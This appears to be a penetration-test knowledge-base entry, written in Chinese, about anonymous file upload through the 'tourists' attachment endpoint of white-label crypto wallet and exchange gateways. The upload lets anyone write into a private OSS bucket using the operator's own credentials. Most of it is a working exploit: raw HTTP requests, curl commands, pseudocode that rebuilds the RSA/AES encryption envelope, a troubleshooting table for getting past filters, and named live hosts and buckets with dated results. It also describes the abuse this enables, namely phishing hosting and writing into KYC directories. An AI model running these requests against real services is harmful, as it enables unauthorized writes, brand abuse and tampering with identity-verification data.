# 白标钱包/交易所移动网关 游客附件接口 零凭证上传（借服务端 OSS 凭据写入私有桶）

> 同一漏洞、同一 handler，已实测三条可达路径：
> - **通道 A｜明文直连**：acemd 实例（task#40 / finding 709），明文 tourists 通道直接免鉴权。
> - **通道 B｜/api 加密信封**：vnolth0w 实例（task#37 / finding 768），明文被掐，只能复刻 encrypt-key + AES-256-ECB 信封打进去，内层仍是同一免鉴权 POST handler。
> - **通道 C｜明文镜像免信封**：ytlaiqqb 实例（task#37 / finding 923），与 B 同品牌同桶（pd17jh），但明文直接可达、连 10 位 NS 都不用，直打 `/wallet/` 前缀。
> 先按第 0 步判通道，不要一上来就套信封；也不要因为同品牌某个实例只开信封，就认定整个品牌都已加固。

## 0. 通道判定与正控

### A / C 通道正控（明文）
```http
GET /AnMjSjfe87/policy/getPolicyByType/4 HTTP/1.1
Host: <HOST>
```
预期 `HTTP/1.1 200 OK` + 业务 JSON。若这里就是 HTML 或 403，先解决出口/代理问题（`curl --noproxy '*'`）再往下。

实例 C（ytlaiqqb）更直接：无需 NS，`POST /wallet/attach/tourists/upload` 即命中（见 §9-C）。

路径族对照（说明鉴权确实存在，只是 tourists 通道被放行）：
```http
GET /AnMjSjfe87/attach/tourists/upload HTTP/1.1
Host: <HOST>
-> HTTP/1.1 401 Unauthorized  (Spring 默认错误体)
```

### B 通道正控（/api 加密信封）
明文被前置拒掉时的典型回显：`POST /api/<NS>/attach/tourists/upload` → 403 `{"message":"H5非法请求"}`；`GET /<NS>/...` → 404 nginx；三台 chat ingress `/attach/*` → 404。此时只有信封可达。

信封格式（密钥从本站 bundle 现取，取法与现成客户端见 kb#39485）：
```
POST /api/<random-uuid>
encrypt-key: base64( RSA_PKCS1(pub, base64(aeskey)) )     # aeskey = 32 字符随机
body:        base64( AES-256-ECB(aeskey, innerJSON) )
innerJSON:   {"method":"GET","path":"/auth/policy/getVersion","uid":""}
```
判据四连：
1. 内层 GET `/auth/policy/getVersion` → 200，解出 code 200（通道活）；
2. 内层 GET `/<NS>/attach/tourists/upload` → 500，解密 `{"code":500,"message":"该方法不支持GET请求方法"}` ⇒ **真实 POST handler 存在，且 tourists 段匿名放行**；
3. 同 NS 随机叶 `/<NS>/attach/tourists/zz9083bf` → 401（对照，说明不是全段裸奔）；
4. 内层 GET 随机路径 → 500 `{"message":"请求路径错误请检查"}`（对照）。

补充：该 attach 模块在 `/<NS>/` 与 `/wallet/` 都注册，内层 GET `/wallet/attach/tourists/upload` 同样回 500「该方法不支持GET请求方法」。

## 1. 明文匿名 multipart 上传（通道 A / C，零 Cookie / 零 Authorization / 零 encrypt 头）
```http
POST /MaILucV5CZ/attach/tourists/upload HTTP/1.1
Host: <HOST>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="poc.png"
Content-Type: image/png

<PNG bytes>
------X
Content-Disposition: form-data; name="uid"

0
------X--
```
```bash
curl -sS --noproxy '*' -X POST 'http://<HOST>/<NS>/attach/tourists/upload' \
  -F 'file=@poc.png;type=image/png' -F 'uid=0'
```
回显：
```json
{"code":200,"data":"https://<BUCKET>.oss-accelerate.aliyuncs.com/wallet/service/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png","message":"上传成功"}
```
对象路径规则：`wallet/<module>/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.<ext>`，`module` 缺省为 `service`。

### 通道 C 变体：不需要 NS，直打 /wallet/
```http
POST /wallet/attach/tourists/upload HTTP/1.1
Host: ytlaiqqb.mtmfxyme.wang
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="chunkNumber"

1
------X
Content-Disposition: form-data; name="chunkSize"

19
------X
Content-Disposition: form-data; name="totalChunks"

1
------X
Content-Disposition: form-data; name="md5"

82ae189c97427e7828da8998a3544f1a
------X
Content-Disposition: form-data; name="name"

artex.png
------X
Content-Disposition: form-data; name="uid"

0
------X
Content-Disposition: form-data; name="file"; filename="control channel.png"
Content-Type: image/png

ARTEX_CANARY_xxxx
------X--
```
chunk 相关字段在本 handler 上非必需但被接受；`file` 部件名与扩展名白名单仍然生效。

## 2. 信封内匿名 multipart 上传（通道 B，零 Cookie / 零 Authorization）
```json
// innerJSON 里的 data 是「原始 multipart 字符串」本身，不是再 base64 一层
{
  "method": "POST",
  "path": "/MaILucV5CZ/attach/tourists/upload",
  "contentType": "multipart/form-data; boundary=----X",
  "params": {"uid": "0"},
  "data": "------X\r\nContent-Disposition: form-data; name=\"file\"; filename=\"artex.png\"\r\nContent-Type: image/png\r\n\r\n<PNG bytes>\r\n------X\r\nContent-Disposition: form-data; name=\"uid\"\r\n\r\n0\r\n------X--\r\n"
}
```
```python
# 极简（伪代码，完整客户端见 kb#39485）
inner_text = json_text_of(inner_dict)                 # 含原始 multipart 的 JSON 文本
body = b64(AES.new(aeskey, AES.MODE_ECB).encrypt(pkcs7_pad(inner_text)))
head = {"encrypt-key": b64(rsa_pkcs1(pub, b64(aeskey)))}
requests.post(f"https://{HOST}/api/{uuid4()}", data=body, headers={**head, "Content-Type": "text/plain"})
```
回显（HTTP 200，正文需自行 AES 解密）：
```json
{"code":200,"data":"https://<BUCKET>.oss-accelerate.aliyuncs.com/wallet/service/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png","message":"上传成功"}
```

**重要陷阱**：网关按 UTF-8 重写 multipart 字符串，二进制字节会被破坏（图片魔数首字节被当成非 UTF-8 字符、再编码时多出一个 UTF-8 前缀字节）。因此通道 B 下 **不要用 sha256 相等作为判据**，用「200 + 返回 OSS URL + 该 URL 匿名 GET 200」判定成立；确需字节一致时改用纯 ASCII 小文件验证传输路径（明文通道 A/C 无此问题，可逐字节比对）。

## 3. 目录/命名空间可控：module=realName（KYC）
```http
POST /MaILucV5CZ/attach/tourists/upload HTTP/1.1
Host: <HOST>
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="file"; filename="k.png"
Content-Type: image/png

<PNG bytes>
------X
Content-Disposition: form-data; name="uid"

0
------X
Content-Disposition: form-data; name="module"

realName
------X--
```
→ `.../wallet/realName/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png`

`module` 只认后端白名单：`module=zzrandom` → 500 `{"message":"数据错误，未知模块"}`。

## 4. 回读（对象公网匿名可读）
```http
GET /wallet/service/tourists/<yyyymmdd>/<yyyymmdd>-<snowflake>.png HTTP/1.1
Host: <BUCKET>.oss-accelerate.aliyuncs.com
```
```http
HTTP/1.1 200 OK
Content-Type: image/png
Content-Length: <n>
Content-Disposition: attachment
x-oss-foc-download: true
Access-Control-Allow-Origin: *
```
判定：`Content-Type` 按扩展名回吐；因带 `Content-Disposition: attachment`，浏览器不会内联渲染（不构成存储型 XSS 的必要条件）。

## 5. 关键一步：证明写入来自服务端 OSS 凭据（桶本身私有）
```http
PUT /sec-test/probe.txt HTTP/1.1
Host: <BUCKET>.oss-accelerate.aliyuncs.com
Content-Type: text/plain

WRITE-TEST
```
```http
HTTP/1.1 403 Forbidden
<Code>AccessDenied</Code><Message>You have no right to access this object because of bucket acl.</Message>
```
`GET /?list-type=2&max-keys=1`、`GET /?acl` 同样 403（`The bucket you access does not belong to you.`）。

结论链：
1) 桶 ACL 私有，匿名 PUT/LIST 全部 403 ⇒ 桶不是公开可写；
2) 应用接口零凭证却能把文件写进桶 ⇒ 应用在服务端持有 OSS AK/SK（或 STS）；
3) 该接口是唯一的匿名写入口 ⇒ 任何外部人可**借用运营方凭据**往其私有桶写对象。

## 6. 判据三件套（缺一不算）
- ① 无 Cookie / 无 Authorization / 无 token 的多部件 POST（明文，或信封内层 POST）→ `200` + `code:200` + 返回 OSS URL；
- ② 该 URL 匿名 GET → `200` 且按扩展名回吐 Content-Type（通道 B 不要比 sha256，见 §2 陷阱）；
- ③ 同桶匿名 `PUT` → `403`（若 PUT 成功则只是桶公开可写，属另一类问题，不要记成这条）。

## 7. 失败排查
| 现象 | 原因 | 处置 |
|---|---|---|
| 401 Spring Unauthorized | 命名空间错，或打了非 tourists 的 attach 通道 | 重新从 APK outer path / 前端 bundle 取 10 位随机命名空间 |
| 401 `{"code":500,"message":"当前请求协议已失效…"}` / `{"status":401,"path":...}` | 打到了 tourists 段内的其它叶（如 fastDfsChunkUpload、uploadFiles、signature） | 只打白名单叶 `attach/tourists/upload` |
| 明文 403「H5非法请求」/ 根 NS 404 nginx / ingress /attach/* 404 | 该实例只放行 /api 信封通道 | 走通道 B，别判「已修复」 |
| 426 `Please upgrade to encrypted requests` / 500 解密异常 | 落到了加密信封过滤器保护的分支，信封格式/密钥不对 | 用本站 bundle 的 pub/key 重做信封 |
| 内层 GET 该路径回 500「该方法不支持GET请求方法」 | 正常——说明是 POST-only handler 且已放行 | 换成内层 POST |
| 200 但返回 HTML/SPA | WAF 或 Cloudflare 兜底 / 本地代理拦截页 | `curl --noproxy '*'`、桌面 UA、先用正控接口确认业务 JSON |
| 400/500 无 URL | 扩展名不在白名单（png/jpg/gif/bmp/mp4）、部件名被改（`image`→500「系统繁忙」）、正文命中 WAF | 用干净真图片、部件名保持 `file` |
| 回读内容与上传字节不一致 | 仅通道 B 的 UTF-8 正文重写 | 换判据（200+URL+可读），或改用明文通道 |
| 上传 200 但回读 403 | 对象级 ACL 未开 public-read | 该条仍成立（服务端凭据写通道），只是托管面受限 |

## 8. 利用边界（已核过，别重复试）
- 扩展名白名单 `.html/.svg/.txt` 及双扩展 `png.html` 一律 500「非合理文件类型」；`.png`/`.PNG` → 200 ⇒ 当前不构成存储型 XSS（再叠加 `Content-Disposition: attachment`）。
- `.png` 文件名 + `Content-Type: text/html` → 200，但对象仍以 `image/png` 回吐，不可执行。
- 文件名带穿越 `../../sec-test/a.png` 被接受，但对象 key 仍为 `wallet/<module>/tourists/<date>/<date>-<雪花ID>.png` ⇒ 不可穿越、不可覆盖已有对象，无供应链/前端配置投毒面。
- 真实滥用面：匿名把任意图片/视频托管在运营方品牌域名下（钓鱼素材、违规内容嫁祸品牌），以及往 `wallet/realName`（KYC）等敏感目录写文件污染审计。
- 取证纪律：只写 1 个 canary 文件，写完即止，不批量写生产桶。

## 9. 实测实例
### A｜明文（task#40 / finding_id=709，2026-11-19）
- HOST `acemd.vadkm2am94map.com`（明文 HTTP），NS `/MaILucV5CZ`，正控 NS `/AnMjSjfe87`
- BUCKET `cappxk0s.oss-accelerate.aliyuncs.com`（cn-hongkong）
- 结果：`wallet/service/tourists/20261119/20261119-1179443190856810496.png`、`wallet/realName/tourists/20261119/20261119-1179443097198002176.png` 均匿名 200 可读；桶 PUT 403。

### B｜/api 信封（task#37 / finding_id=768，2026-11-19）
- HOST `vnolth0w.mtmfxyme.wang`（HTTPS），NS `/MaILucV5CZ`，正控 NS `/AnMjSjfe87`
- BUCKET `pd17jh.oss-accelerate.aliyuncs.com`
- 明文 `/api/<NS>/attach/tourists/upload` → 403「H5非法请求」；`/<NS>/...` → 404 nginx ⇒ 只走信封
- 信封内匿名 POST → 200 `{"code":200,"data":"https://pd17jh.oss-accelerate.aliyuncs.com/wallet/service/tourists/20261119/20261119-1179471932643737600.png","message":"上传成功"}`
- `module=realName` → 200 `.../wallet/realName/tourists/20261119/20261119-1179472124809969664.png`
- 回读 200 image/png、84B、`Content-Disposition: attachment`（字节被 UTF-8 重写，见 §2 陷阱）
- 同桶 PUT/`?list-type=2`/`?acl` 全 403

### C｜明文镜像免信封（task#37 / finding_id=923，2026-11-20）
- HOST `ytlaiqqb.mtmfxyme.wang`（HTTPS，与 B 同品牌的明文镜像）
- BUCKET `pd17jh.oss-accelerate.aliyuncs.com`（**与 B 同桶**）
- 无需 10 位 NS、无需信封，直打 `POST /wallet/attach/tourists/upload`（multipart 带 chunkNumber/chunkSize/totalChunks/md5/name/file/uid=0）→ 200 `wallet/service/tourists/20261120/20261120-1179707090185617408.png`
- 该 URL 零 Cookie GET → 200、SIZE=21，BODY 与提交 canary **逐字节一致**（明文通道无 UTF-8 重写）
- 追加 `module=realName` → 200 `wallet/realName/tourists/20261120/20261120-1179706527343575040.png`，回读 200 SIZE=21 内容一致（KYC 目录可写）
- 阴性对照（证明精确白名单）：`GET /wallet/zzqcanary7b85` → 401 `{"code":500,"message":"当前请求协议已失效，请联系客服处理！"}`；`/wallet/attach/tourists/fastDfsChunkUpload` → 401 `{"status":401,"path":"/attach/tourists/fastDfsChunkUpload"}`；`/wallet/attach/upload`、`/wallet/attach/save/ossFile`、`/wallet/attach/signature`、`/wallet/attach/tourists/uploadFiles` 均 401
- 结论：与 B 同品牌同桶，但该镜像明文直连免信封 ⇒ 信封要求是**逐实例网关配置**，不是品牌级；遇到同品牌其它镜像先按 §0 试明文。